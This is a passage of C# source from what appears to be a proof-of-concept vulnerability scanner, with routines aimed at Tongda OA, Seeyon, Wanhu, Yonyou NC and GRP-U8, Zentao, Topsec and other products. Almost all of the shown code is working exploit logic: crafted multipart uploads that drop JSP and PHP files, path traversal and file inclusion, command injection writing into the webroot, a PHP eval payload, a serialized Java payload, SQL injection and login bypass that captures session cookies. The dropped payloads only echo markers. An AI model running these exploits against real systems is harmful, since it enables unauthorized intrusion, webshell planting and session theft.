    }

    private static async Task<PocOutcome> SeeyonWpsVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        var fileName = PocText.Token(8) + ".jsp";
        var result = await SeeyonWpsAsync(execution, fileName, JspMarker(marker)).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Check.StatusCode == 200 && result.Check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", result.Upload, result.Check, matched, matched ? "wpsAssistServlet 上传标记已执行" : "上传或 JSP 标记检查失败").ConfigureAwait(false);
    }

    private static string Tongda2016Body(string fileName, string shell) =>
        "--00content0boundary00\r\nContent-Disposition: form-data; name=\"CONFIG[fileFieldName]\"\r\n\r\nff\r\n--00content0boundary00\r\nContent-Disposition: form-data; name=\"CONFIG[fileMaxSize]\"\r\n\r\n1000000000\r\n--00content0boundary00\r\nContent-Disposition: form-data; name=\"CONFIG[filePathFormat]\"\r\n\r\n"
        + fileName + "\r\n--00content0boundary00\r\nContent-Disposition: form-data; name=\"CONFIG[fileAllowFiles][]\"\r\n\r\n.php\r\n--00content0boundary00\r\nContent-Disposition: form-data; name=\"ff\"; filename=\"t.php\"\r\nContent-Type: text/plain\r\n\r\n"
        + shell + "\r\n\r\n--00content0boundary00\r\nContent-Disposition: form-data; name=\"mufile\"\r\n\r\nSubmit\r\n--00content0boundary00--";

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check)> Tongda2016Async(PocExecution execution, string fileName, string shell)
    {
        const string path = "/module/ueditor/php/action_upload.php?action=uploadfile";
        var entry = await execution.GetAsync(path).ConfigureAwait(false);
        if (entry.StatusCode != 200) return (entry, entry);
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=00content0boundary00");
        var upload = await execution.SendAsync("POST", path, Tongda2016Body(fileName, shell), headers).ConfigureAwait(false);
        var check = await execution.GetAsync(fileName + ".php").ConfigureAwait(false);
        return (upload, check);
    }

    private static async Task<PocOutcome> Tongda2016VerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        var result = await Tongda2016Async(execution, "test", PhpMarker(marker, false)).ConfigureAwait(false);
        var matched = result.Check.StatusCode == 200 && result.Check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", result.Upload, result.Check, matched, matched ? "通达 2016 上传 PHP 标记已执行" : "入口、上传或 PHP 标记检查失败").ConfigureAwait(false);
    }

    private static string TongdaIncludeBody(string shell) =>
        "------WebKitFormBoundaryBwVAwV3O4sifyhr3\r\nContent-Disposition: form-data; name=\"UPLOAD_MODE\"\r\n\r\n2\r\n------WebKitFormBoundaryBwVAwV3O4sifyhr3\r\nContent-Disposition: form-data; name=\"P\"\r\n\r\n\r\n------WebKitFormBoundaryBwVAwV3O4sifyhr3\r\nContent-Disposition: form-data; name=\"DEST_UID\"\r\n\r\n1\r\n------WebKitFormBoundaryBwVAwV3O4sifyhr3\r\nContent-Disposition: form-data; name=\"ATTACHMENT\"; filename=\"jpg\"\r\nContent-Type: image/jpeg\r\n\r\n"
        + shell + "\r\n------WebKitFormBoundaryBwVAwV3O4sifyhr3--";

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check)> TongdaIncludeAsync(PocExecution execution, string shell)
    {
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=----WebKitFormBoundaryBwVAwV3O4sifyhr3");
        var upload = await execution.SendAsync("POST", "/ispirit/im/upload.php", TongdaIncludeBody(shell), headers).ConfigureAwait(false);
        if (upload.StatusCode != 200 || !upload.Text.Contains("OK", StringComparison.Ordinal)) return (upload, upload);
        var path = execution.Capture(@"@(.+)\|jpg", upload.Text).Replace("_", "/", StringComparison.Ordinal) + ".jpg";
        if (path == ".jpg") return (upload, upload);
        var check = await execution.GetAsync("/ispirit/interface/gateway.php?json={\"url\":\"/general/../../attach/im/" + path + "\"}").ConfigureAwait(false);
        return (upload, check);
    }

    private static async Task<PocOutcome> TongdaIncludeVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        var result = await TongdaIncludeAsync(execution, PhpMarker(marker, false)).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Upload.Text.Contains("OK", StringComparison.Ordinal)
            && result.Check.StatusCode == 200 && result.Check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", result.Upload, result.Check, matched, matched ? "通达文件包含已执行随机 PHP 标记" : "上传、路径解析或包含检查失败").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> TongdaVoteVerifyAsync(PocExecution execution)
    {
        const string path = "/mobile/api/qyapp.vote.submit.php";
        var entry = await execution.GetAsync(path).ConfigureAwait(false);
        if (entry.StatusCode != 200) return PocOutcome.No("投票接口入口未返回 HTTP 200", entry);
        const string trueBody = "submitData={\"a\":{\"vote_type\":\"1\",\"vote_id\":\"if((select 995=995),1,2*1e308)\",\"value\":\"1\"}}";
        const string falseBody = "submitData={\"a\":{\"vote_type\":\"1\",\"vote_id\":\"if((select 3353=14451),1,2*1e308)\",\"value\":\"1\"}}";
        var headers = PocRules.Headers("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:103.0) Gecko/20100101 Firefox/103.0", "Content-Type", Form);
        var truth = await execution.SendAsync("POST", path, trueBody, headers).ConfigureAwait(false);
        var falsity = await execution.SendAsync("POST", path, falseBody, headers).ConfigureAwait(false);
        var matched = falsity.Text.Length > truth.Text.Length && falsity.Text.Contains("请联系管理员", StringComparison.Ordinal);
        var outcome = PocOutcome.From(matched, matched ? "真假条件响应长度与错误文案形成盲注差异" : "未形成预期布尔盲注差异", falsity);
        outcome.Data["payload"] = trueBody;
        outcome.Data["true_length"] = truth.Text.Length.ToString();
        outcome.Data["false_length"] = falsity.Text.Length.ToString();
        return outcome;
    }

    private static async Task<PocOutcome> TongdaAliVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        const string fileName = "fb6790f7.php";
        var shell = $"<?php echo \"{marker.A}\".\"{marker.B}\";";
        var encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes($"file_put_contents('../../{fileName}','{shell}');"));
        var body = "--502f67681799b07e4de6b503655f5cae\r\nContent-Disposition: form-data; name=\"file\"; filename=\"fb6790f7.json\"\r\nContent-Type: application/octet-stream\r\n\r\n{\"modular\":\"AllVariable\",\"a\":\"" + encoded
            + "\",\"dataAnalysis\":\"{\\\"a\\\":\\\"錦',$BackData[dataAnalysis] => eval(base64_decode($BackData[a])));/*\\\"}\"}\r\n--502f67681799b07e4de6b503655f5cae--";
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=502f67681799b07e4de6b503655f5cae");
        var upload = await execution.SendAsync("POST", "/mobile/api/api.ali.php", body, headers).ConfigureAwait(false);
        if (upload.StatusCode != 200) return PocOutcome.No("api.ali.php 上传未返回 HTTP 200", upload);
        var month = DateTime.Now.ToString("yyMM");
        var trigger = await execution.GetAsync("/inc/package/work.php?id=../../../../../myoa/attach/approve_center/" + month + "/%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E.fb6790f7").ConfigureAwait(false);
        if (trigger.StatusCode != 200) return PocOutcome.No("work.php 触发未返回 HTTP 200", trigger);
        var check = await execution.SendAsync("GET", "/" + fileName, body, headers).ConfigureAwait(false);
        var matched = check.StatusCode == 200 && check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "api.ali.php 写入 PHP 标记已执行" : "生成的 fb6790f7.php 未返回标记", check);
    }

    private static async Task<PocOutcome> TopsecVerifyAsync(PocExecution execution)
    {
        var marker = Marker().Value;
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", Form);
        var path = "/view/IPV6/naborTable/static_convert.php?blocks[0]=||  echo '" + marker + "' > /var/www/html/1.txt%0A";
        var write = await execution.GetAsync(path, headers).ConfigureAwait(false);
        if (write.StatusCode != 200) return PocOutcome.No("Topsec 写入请求未返回 HTTP 200", write);
        var check = await execution.GetAsync("/1.txt", headers).ConfigureAwait(false);
        var matched = check.StatusCode == 200 && check.Text.Contains(marker, StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "Topsec /1.txt 包含随机命令标记" : "Topsec /1.txt 实际响应未通过校验", check);
    }

    private static string WangkangBody(string shell)
    {
        return JsonSerializer.Serialize(new
        {
            action = "SSLVPN_Resource", method = "deleteImage",
            data = new[] { new { data = new[] { "/var/www/html/b.txt;echo '" + shell + "'>/var/www/html/test.php" } } },
            type = "rpc", tid = 17,
        });
    }

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check)> WangkangAsync(PocExecution execution, string shell)
    {
        var headers = PocRules.Headers("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:55.0) Gecko/20100101 Firefox/55.0",
            "Cookie", "PHPSESSID=e3ctlj1s8b5oblktckrk4anjh7; ys-active_page=s%3A", "Content-Type", "application/json");
        var upload = await execution.SendAsync("POST", "/directdata/direct/router", WangkangBody(shell), headers, "application/json").ConfigureAwait(false);
        var check = upload;
        if (upload.StatusCode == 200 && upload.Text.Contains("SSLVPN_Resource", StringComparison.Ordinal))
            check = await execution.GetAsync("test.php").ConfigureAwait(false);
        return (upload, check);
    }

    private static async Task<PocOutcome> WangkangVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        var result = await WangkangAsync(execution, PhpMarker(marker)).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Upload.Text.Contains("SSLVPN_Resource", StringComparison.Ordinal)
            && result.Check.StatusCode == 200 && result.Check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", result.Upload, result.Check, matched, matched ? "网康命令注入写入的 PHP 标记已执行" : "命令请求或 test.php 标记检查失败").ConfigureAwait(false);
    }

    private static string WanhuControllerBody(string shell) =>
        "--KPmtcldVGtT3s8kux_aHDDZ4-A7wRsken5v0\r\nContent-Disposition: form-data; name=\"file\"; filename=\"cmd.jsp\"\r\nContent-Type: application/octet-stream\r\nContent-Transfer-Encoding: binary\r\n\r\n"
        + shell + "\r\n--KPmtcldVGtT3s8kux_aHDDZ4-A7wRsken5v0--";

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check, string FileName)> WanhuControllerAsync(PocExecution execution, string shell)
    {
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=KPmtcldVGtT3s8kux_aHDDZ4-A7wRsken5v0");
        var upload = await execution.SendAsync("POST", "/defaultroot/upload/fileUpload.controller", WanhuControllerBody(shell), headers).ConfigureAwait(false);
        var fileName = execution.Capture(@"\d+\.jsp", upload.Text, 0);
        var check = upload;
        if (upload.StatusCode == 200 && fileName.Length > 0) check = await execution.GetAsync("/defaultroot/upload/html/" + fileName).ConfigureAwait(false);
        return (upload, check, fileName);
    }

    private static async Task<PocOutcome> WanhuControllerVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        var result = await WanhuControllerAsync(execution, JspMarker(marker)).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.FileName.Length > 0 && result.Check.StatusCode == 200
            && result.Check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", result.Upload, result.Check, matched, matched ? "万户 fileUpload.controller 标记 JSP 已执行" : "上传、文件名解析或标记检查失败").ConfigureAwait(false);
    }

    private const string WanhuSmartPath = "/defaultroot/extension/smartUpload.jsp?path=information&mode=add&fileName=infoPicName&saveName=infoPicSaveName&tableName=infoPicTable&fileMaxSize=0&fileMaxNum=0&fileType=gif,jpg,bmp,jsp,png&fileMinWidth=0&fileMinHeight=0&fileMaxWidth=0&fileMaxHeight=0";

    private static string WanhuSmartBody(string shell) =>
        "------WebKitFormBoundarynNQ8hoU56tfSwBVU\r\nContent-Disposition: form-data; name=\"photo\"; filename=\"0xold6.jsp\"\r\nContent-Type: application/octet-stream\r\n\r\n"
        + shell + "\r\n------WebKitFormBoundarynNQ8hoU56tfSwBVU\r\nContent-Disposition: form-data; name=\"continueUpload\"\r\n\r\n1\r\n------WebKitFormBoundarynNQ8hoU56tfSwBVU\r\nContent-Disposition: form-data; name=\"submit\"\r\n\r\n上传继续\r\n------WebKitFormBoundarynNQ8hoU56tfSwBVU--";

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check, string FileName)> WanhuSmartAsync(PocExecution execution, string shell)
    {
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=----WebKitFormBoundarynNQ8hoU56tfSwBVU");
        var upload = await execution.SendAsync("POST", WanhuSmartPath, WanhuSmartBody(shell), headers).ConfigureAwait(false);
        var fileName = execution.Capture(@"\+""(\d+\.jsp)""\+", upload.Text);
        var check = upload;
        if (upload.StatusCode == 200 && fileName.Length > 0) check = await execution.GetAsync("/defaultroot/upload/information/" + fileName).ConfigureAwait(false);
        return (upload, check, fileName);
    }

    private static async Task<PocOutcome> WanhuSmartVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        var result = await WanhuSmartAsync(execution, JspMarker(marker)).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.FileName.Length > 0 && result.Check.StatusCode == 200
            && result.Check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", result.Upload, result.Check, matched, matched ? "万户 smartUpload 标记 JSP 已执行" : "上传、文件名解析或标记检查失败").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> ChanjetVerifyAsync(PocExecution execution)
    {
        const string body = "username=%22'%20or%201%3d1%3b%22&password=%018d8cbc8bfc24f018&ClientStatus=1";
        var headers = PocRules.Headers("User-Agent", FirefoxAgent, "Content-Type", "application/x-www-form-urlencoded; charset=UTF-8", "X-Requested-With", "XMLHttpRequest", "DNT", "1");
        var response = await execution.SendAsync("POST", "/GNRemote.dll?GNFunction=LoginServer&decorator=text_wrap&frombrowser=esl", body, headers).ConfigureAwait(false);
        var cookie = response.Header("Set-Cookie");
        var session = execution.Capture("GNSESSIONID=(.+)", cookie);
        var matched = response.StatusCode == 200 && response.Text.Contains("{\"RetCode\":0}", StringComparison.Ordinal)
            && cookie.Length > 0 && session.Length > 0;
        var outcome = PocOutcome.From(matched, matched ? "畅捷通注入登录取得 GNSESSIONID" : "登录注入响应或 GNSESSIONID 不完整", response);
        outcome.Data["GNSESSIONID"] = session;
        outcome.Data["payload"] = body;
        return outcome;
    }

    private static string GrpProxyBody(string query) => "cVer=9.8.0&dp=<?xml version=\"1.0\" encoding=\"GB2312\"?><R9PACKET version=\"1\"><DATAFORMAT>XML</DATAFORMAT><R9FUNCTION> <NAME>AS_DataRequest</NAME><PARAMS><PARAM> <NAME>ProviderName</NAME><DATA format=\"text\">DataSetProviderData</DATA></PARAM><PARAM> <NAME>Data</NAME><DATA format=\"text\">"
        + query + "</DATA></PARAM></PARAMS> </R9FUNCTION></R9PACKET>";

    private static Task<NativeHttpResponse> GrpProxySendAsync(PocExecution execution, string query) =>
        execution.SendAsync("POST", "/Proxy", GrpProxyBody(query), FormHeaders());

    private static async Task<PocOutcome> GrpProxyVerifyAsync(PocExecution execution)
    {
        var response = await GrpProxySendAsync(execution, "select @@version").ConfigureAwait(false);
        if (response.StatusCode != 200 || !response.Text.Contains("Microsoft SQL Server", StringComparison.Ordinal))
            return PocOutcome.No("Proxy 未返回 Microsoft SQL Server 版本", response);
        var token = PocText.Token(6);
        var error = await GrpProxySendAsync(execution, token).ConfigureAwait(false);
        var matched = error.Text.Contains("错误代码", StringComparison.Ordinal) && error.Text.Contains(token, StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "Proxy SQL 版本与错误回显均匹配" : "无效查询未返回预期错误代码与随机串", error);
    }

    private static string GrpUploadPath(string fileName) => "/UploadFileData?action=upload_file"
        + string.Concat(Enumerable.Repeat("&1=1", 28)) + "&foldername=%2e%2e%2f&filename=" + fileName + "&filename=1.jpg";

    private static string GrpUploadBody(string shell) =>
        "------WebKitFormBoundary92pUawKc\r\n\r\nContent-Disposition: form-data; name=\"myFile\";filename=\"test.jpg\"\r\n\r\n" + shell + "\r\n------WebKitFormBoundary92pUawKc--";

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check)> GrpUploadAsync(PocExecution execution, string fileName, string shell)
    {
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data");
        var upload = await execution.SendAsync("POST", GrpUploadPath(fileName), GrpUploadBody(shell), headers).ConfigureAwait(false);
        var check = upload;
        if (upload.StatusCode == 200 && upload.Text.Contains("parent.showSucceedMsg()", StringComparison.Ordinal))
            check = await execution.GetAsync("/R9iPortal/" + fileName).ConfigureAwait(false);
        return (upload, check);
    }

    private static async Task<PocOutcome> GrpUploadVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        const string fileName = "testing.jsp";
        var result = await GrpUploadAsync(execution, fileName, JspMarker(marker)).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Upload.Text.Contains("parent.showSucceedMsg()", StringComparison.Ordinal)
            && result.Check.StatusCode == 200 && result.Check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", result.Upload, result.Check, matched, matched ? "GRP-U8 上传标记 JSP 已执行" : "GRP-U8 上传或标记检查失败").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> NcFileReceiveVerifyAsync(PocExecution execution)
    {
        var headers = PocRules.Headers("User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/74.0.3729.169 Safari/537.36",
            "Content-Type", "multipart/form-data;", "Referer", "https://google.com");
        var home = await execution.GetAsync("", headers).ConfigureAwait(false);
        if (home.StatusCode != 200) return PocOutcome.No("NC 首页未返回 HTTP 200", home);
        const string data = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAACdAAJRklMRV9OQU1FdAAJYmQzYmQuanNwdAAQVEFSR0VUX0ZJTEVfUEFUSHQAEC4vd2ViYXBwcy9uY193ZWJ4PCVvdXQucHJpbnQoIjl1WTE5M1pXSjRQQ1Z2ZFhRdWNISnBiblFvSW1GaVkyUmxaIik7JT4=";
        var upload = await execution.SendBytesAsync("POST", "/servlet/FileReceiveServlet", Convert.FromBase64String(data), headers, "multipart/form-data;").ConfigureAwait(false);
        if (upload.StatusCode != 200) return PocOutcome.No("FileReceiveServlet 上传未返回 HTTP 200", upload);
        var check = await execution.GetAsync("/bd3bd.jsp", headers).ConfigureAwait(false);
        const string marker = "9uY193ZWJ4PCVvdXQucHJpbnQoImFiY2RlZ";
        var matched = check.StatusCode == 200 && check.Text.Contains(marker, StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "FileReceiveServlet 写入的 bd3bd.jsp 包含固定标记" : "bd3bd.jsp 未返回固定标记", check);
    }

    private static string NcUploadBody(string shell) =>
        "------WebKitFormBoundary7xAs1xFvk4lUjuhF\r\nContent-Disposition: form-data; name=\"upload\"; filename=\"abc.jsp\"\r\nContent-Type: application/octet-stream\r\n\r\n"
        + shell + "\r\n\r\n------WebKitFormBoundary7xAs1xFvk4lUjuhF--";

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check)> NcUploadAsync(PocExecution execution, string shell, bool verify)
    {
        var headers = PocRules.Headers("User-Agent", ChromeAgent, "Content-Type", "multipart/form-data; boundary=----WebKitFormBoundary7xAs1xFvk4lUjuhF");
        var upload = await execution.SendAsync("POST", "/uapim/upload/grouptemplet?groupid=3&fileType=jsp", NcUploadBody(shell), headers).ConfigureAwait(false);
        var canCheck = upload.StatusCode == 200 && (!verify || upload.Header("error").Contains("Invalid", StringComparison.Ordinal));
        var check = canCheck ? await execution.GetAsync("/uapim/static/pages/3/head.jsp").ConfigureAwait(false) : upload;
        return (upload, check);
    }

    private static async Task<PocOutcome> NcUploadVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        var result = await NcUploadAsync(execution, JspMarker(marker), true).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Upload.Header("error").Contains("Invalid", StringComparison.Ordinal)
            && result.Check.StatusCode == 200 && result.Check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", result.Upload, result.Check, matched, matched ? "NC head.jsp 上传标记已执行" : "NC 上传 error 响应头或标记检查失败").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> NcRceVerifyAsync(PocExecution execution)
    {
        var response = await execution.GetAsync("/servlet//~ic/bsh.servlet.BshServlet", FormHeaders(FirefoxAgent)).ConfigureAwait(false);
        var matched = response.StatusCode == 200 && response.Text.Contains("BeanShell Test Servle", StringComparison.Ordinal);
        return PocOutcome.From(matched, matched ? "NC BeanShell 测试 Servlet 可未授权访问" : "BeanShell Servlet 指纹不匹配", response);
    }

    private static async Task<(NativeHttpResponse Upload, NativeHttpResponse Check, string Path)> KsoaAsync(PocExecution execution, string fileName, string shell)
    {
        var headers = PocRules.Headers("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/86.0.4240.198 Safari/537.36");
        var upload = await execution.SendAsync("POST", "/servlet/com.sksoft.bill.ImageUpload?filepath=/&filename=" + fileName, shell, headers).ConfigureAwait(false);
        var path = execution.Capture("(?<=<root>).*(?=</root>)", upload.Text, 0);
        var check = upload;
        if (upload.StatusCode == 200 && path.Length > 0) check = await execution.GetAsync(path).ConfigureAwait(false);
        return (upload, check, path);
    }

    private static async Task<PocOutcome> KsoaVerifyAsync(PocExecution execution)
    {
        var marker = Marker();
        var result = await KsoaAsync(execution, "test.jsp", JspMarker(marker)).ConfigureAwait(false);
        var matched = result.Upload.StatusCode == 200 && result.Path.Length > 0 && result.Check.StatusCode == 200
            && result.Check.Text.Contains(marker.Value, StringComparison.Ordinal);
        return await UploadOutcomeAsync(execution, "", result.Upload, result.Check, matched, matched ? "KSOA 上传标记 JSP 已执行" : "KSOA 上传、路径提取或标记检查失败").ConfigureAwait(false);
    }

    private static async Task<PocOutcome> ZentaoVerifyAsync(PocExecution execution)
    {
        var number = Random.Shared.NextInt64(1000000000, 10000000000).ToString();
        var md5 = Convert.ToHexString(MD5.HashData(Encoding.UTF8.GetBytes(number))).ToLowerInvariant();
        var body = "account=admin'+and+(select+extractvalue(1,concat(0x7e,(MD5(" + number + ")),0x7e)))#";
        var path = "/zentao/user-login.html";
        var headers = PocRules.Headers("User-Agent", FirefoxAgent, "Content-Type", Form, "Connection", "close", "Accept-Encoding", "gzip, deflate", "Referer", execution.Url(path));
        var response = await execution.SendAsync("POST", path, body, headers).ConfigureAwait(false);
        var fragment = md5[3..^3];
        var matched = response.Text.Contains("XPATH syntax error", StringComparison.Ordinal) && response.Text.Contains(fragment, StringComparison.Ordinal);
        var outcome = PocOutcome.From(matched, matched ? "禅道 XPATH 报错泄露随机 MD5" : "禅道响应未包含预期 XPATH/MD5 证据", response);
        outcome.Data["payload"] = body;
        outcome.Data["md5_fragment"] = fragment;
        return outcome;
    }
}
